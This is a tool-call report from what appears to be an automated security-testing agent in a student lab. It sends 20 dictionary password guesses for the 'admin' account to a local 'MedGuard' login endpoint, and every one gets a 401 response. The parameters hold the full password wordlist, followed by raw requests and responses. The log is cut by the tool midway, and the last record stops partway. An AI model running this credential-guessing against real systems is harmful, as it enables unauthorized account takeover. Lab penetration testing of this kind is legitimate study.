# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3Moj8v8B39ZlmWNKx9H6J4X0msN
- **Identifier**: admin_pw_batch

## Parameters

### Parsed Parameters (YAML)

``````````yaml
body: '{"username":"admin","password":"{{params(p)}}"}'
concurrent: 5
content-type: application/json
delay-seconds: 0
form: {}
fuzztag: true
https: auto
max-body-size: 4096
max-requests: 20
method: POST
query: {}
redirect-times: 3
regexp-match: successful|userID
runtime_id: e119de6d-4522-4e12-b239-d605f5525aca
timeout: 10
url: http://127.0.0.1:5003/login
variables:
    p:
        - adminadmin
        - MedGuard2024
        - medguard2024
        - P@ssw0rd
        - "123456789"
        - iloveyou
        - abc123
        - monkey
        - dragon
        - master
        - football
        - welcome
        - password1
        - qwerty123
        - 1q2w3e4r
        - test123
        - admin1234
        - root123
        - pass123
        - trustno1
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 34,
      "duration_ms": 40,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "successful|userID",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/json\r\nContent-Length: 44\r\n\r\n{\"username\":\"admin\",\"password\":\"adminadmin\"}",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 271,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:27:39 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2004659637.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:27:39 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_received": true,
      "response_size": 209,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 34,
      "duration_ms": 56,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "successful|userID",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/json\r\nContent-Length: 46\r\n\r\n{\"username\":\"admin\",\"password\":\"MedGuard2024\"}",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 273,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:27:39 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3130858566.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:27:39 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_received": true,
      "response_size": 209,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 34,
      "duration_ms": 45,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "successful|userID",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/json\r\nContent-Length: 46\r\n\r\n{\"username\":\"admin\",\"password\":\"medguard2024\"}",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 273,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:27:39 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-787454896.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:27:39 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_received": true,
      "response_size": 209,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 34,
      "duration_ms": 58,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "successful|userID",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/json\r\nContent-Length: 42\r\n\r\n{\"username\":\"admin\",\"password\":\"P@ssw0rd\"}",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 269,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:27:39 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2646730638.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:27:39 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_received": true,
      "response_size": 209,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 34,
      "duration_ms": 50,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "successful|userID",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/json\r\nContent-Length: 43\r\n\r\n{\"username\":\"admin\",\"password\":\"123456789\"}",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 270,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:27:39 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1114225523.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:27:39 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_received": true,
      "response_size": 209,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 34,
      "duration_ms": 27,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "successful|userID",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/json\r\nContent-Length: 42\r\n\r\n{\"username\":\"admin\",\"password\":\"iloveyou\"}",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 269,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:27:39 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2386400361.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:27:39 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_received": true,
      "response_size": 209,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 34,
      "duration_ms": 26,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 7,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "successful|userID",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/json\r\nContent-Length: 40\r\n\r\n{\"username\":\"admin\",\"password\":\"abc123\"}",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 267,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:27:39 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1603286286.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:27:39 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_received": true,
      "response_size": 209,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 34,
      "duration_ms": 29,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 8,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "successful|userID",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/json\r\nContent-Length: 40\r\n\r\n{\"username\":\"admin\",\"password\":\"monkey\"}",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 267,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:27:39 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3155187751.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:27:39 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_received": true,
      "response_size": 209,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 34,
      "duration_ms": 24,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 9,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "successful|userID",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/json\r\nContent-Length: 40\r\n\r\n{\"username\":\"admin\",\"password\":\"dragon\"}",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 267,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:27:39 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1603892425.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:27:39 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_received": true,
      "response_size": 209,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 34,
      "duration_ms": 29,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 10,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "successful|userID",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/json\r\nContent-Length: 40\r\n\r\n{\"username\":\"admin\",\"password\":\"master\"}",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 267,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:27:39 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4279347997.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:27:39 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_received": true,
      "response_size": 209,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 34,
      "duration_ms": 34,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 11,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "successful|userID",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/json\r\nContent-Length: 42\r\n\r\n{\"username\":\"admin\",\"password\":\"football\"}",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 269,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:27:39 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3893126558.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:27:39 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_received": true,
      "response_size": 209,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 34,
      "duration_ms": 22,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 12,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "successful|userID",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/json\r\nContent-Length: 41\r\n\r\n{\"username\":\"admin\",\"password\":\"welcome\"}",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 268,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:27:39 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1678786710.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:27:39 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_received": true,
      "response_size": 209,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 34,
      "duration_ms": 22,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 13,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "successful|userID",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/json\r\nContent-Length: 43\r\n\r\n{\"username\":\"admin\",\"password\":\"password1\"}",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 270,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:27:39 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-872500821.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:27:39 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_received": true,
      "response_size": 209,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 34,
      "duration_ms": 29,
      "filter_reason":

... [truncated 4321 tokens, 54760 bytes and 1308 lines from the middle; inspect artifacts (see ARTIFACT: paths)] ...

0.1:5003/login -> status=401, body=34 bytes, duration=50ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/20] http://127.0.0.1:5003/login -> status=401, body=34 bytes, duration=56ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/20] http://127.0.0.1:5003/login -> status=401, body=34 bytes, duration=58ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [6/20] http://127.0.0.1:5003/login -> status=401, body=34 bytes, duration=27ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [7/20] http://127.0.0.1:5003/login -> status=401, body=34 bytes, duration=26ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [9/20] http://127.0.0.1:5003/login -> status=401, body=34 bytes, duration=24ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [8/20] http://127.0.0.1:5003/login -> status=401, body=34 bytes, duration=29ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [10/20] http://127.0.0.1:5003/login -> status=401, body=34 bytes, duration=29ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [12/20] http://127.0.0.1:5003/login -> status=401, body=34 bytes, duration=22ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [11/20] http://127.0.0.1:5003/login -> status=401, body=34 bytes, duration=34ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [13/20] http://127.0.0.1:5003/login -> status=401, body=34 bytes, duration=22ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [15/20] http://127.0.0.1:5003/login -> status=401, body=34 bytes, duration=23ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [14/20] http://127.0.0.1:5003/login -> status=401, body=34 bytes, duration=29ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [16/20] http://127.0.0.1:5003/login -> status=401, body=34 bytes, duration=24ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [18/20] http://127.0.0.1:5003/login -> status=401, body=34 bytes, duration=20ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [17/20] http://127.0.0.1:5003/login -> status=401, body=34 bytes, duration=31ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [19/20] http://127.0.0.1:5003/login -> status=401, body=34 bytes, duration=26ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [20/20] http://127.0.0.1:5003/login -> status=401, body=34 bytes, duration=30ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-792183054.txt
[info] === Batch Request Summary ===
Total: 20, Sent: 20, Responses: 20, Filtered: 0, Transport errors: 0
Status distribution: map[401:20]

--- Request #1 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 40ms
request #1 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 44

{"username":"admin","password":"adminadmin"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2004659637.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:27:39 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #2 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 56ms
request #2 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 46

{"username":"admin","password":"MedGuard2024"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3130858566.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:27:39 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #3 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 45ms
request #3 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 46

{"username":"admin","password":"medguard2024"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-787454896.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:27:39 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #4 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 58ms
request #4 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 42

{"username":"admin","password":"P@ssw0rd"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2646730638.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:27:39 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #5 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 50ms
request #5 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 43

{"username":"admin","password":"123456789"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1114225523.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:27:39 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #6 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 27ms
